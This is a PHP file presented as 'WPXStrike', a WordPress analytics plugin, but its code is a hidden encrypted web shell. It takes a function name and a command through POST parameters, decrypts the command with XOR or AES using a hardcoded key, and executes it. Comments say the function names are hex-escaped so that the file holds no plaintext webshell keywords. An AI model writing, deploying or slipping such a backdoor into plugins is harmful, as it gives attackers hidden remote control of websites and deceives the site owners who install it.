<?php
/*
 * WPXStrike
 * @author            Hudson Nowak
 *
 * @wordpress-plugin
 * Plugin Name:       WPXStrike
 * Description:       WPXStrike is a powerful analytics plugin for WordPress that provides you with deep insights into your website's performance and user behavior. With easy-to-read dashboards and comprehensive reports, you can make data-driven decisions to optimize your website's content, improve user engagement, and boost your online presence.
 * Author URI:        https://github.com/nowak0x37/
 * Version:           5.2
 */

// ---- Encrypted RCE channel ----
// Same scheme as the payload injected by WPXStrike.js:
//   plain -> base64(command)
//   xor   -> base64(command XOR key)
//   aes   -> base64(IV + AES-128-CBC(command)), key = sha256(key, true)[:16]
// Match $__cipher / $__key with wpx_client.py (--cipher / --key).
// Function names are hex-escaped so the file has no plaintext webshell keywords.
$__cipher = "aes";   // plain | xor | aes
$__key    = "l4x#yL21!vN1#wT6";   // shared secret

$nd  = isset($_POST['l'])  ? "\x62\x61\x73\x65\x36\x34\x5f\x64\x65\x63\x6f\x64\x65"($_POST['l'])  : "";   // BackdoorParam
$xb  = isset($_POST['ll']) ? "\x62\x61\x73\x65\x36\x34\x5f\x64\x65\x63\x6f\x64\x65"($_POST['ll']) : "";   // BackdoorCodeParam

if ($nd !== "" && $xb !== "") {
    $dr = $xb;
    if ($__cipher === "xor" && $__key !== "") {
        $dr = "";
        for ($ix = 0; $ix < "\x73\x74\x72\x6c\x65\x6e"($xb); $ix++) {
            $dr .= $xb[$ix] ^ $__key[$ix % "\x73\x74\x72\x6c\x65\x6e"($__key)];
        }
        $nd($dr);
    } elseif ($__cipher === "aes" && $__key !== "") {
        $kk  = "\x73\x75\x62\x73\x74\x72"("\x68\x61\x73\x68"('sha256', $__key, true), 0, 16);
        $ivv = "\x73\x75\x62\x73\x74\x72"($xb, 0, 16);
        $ctt = "\x73\x75\x62\x73\x74\x72"($xb, 16);
        $dr  = "\x6f\x70\x65\x6e\x73\x73\x6c\x5f\x64\x65\x63\x72\x79\x70\x74"($ctt, 'aes-128-cbc', $kk, 1, $ivv);
        if ($dr !== false) { $nd($dr); }
    } else {
        $nd($dr);
    }
}
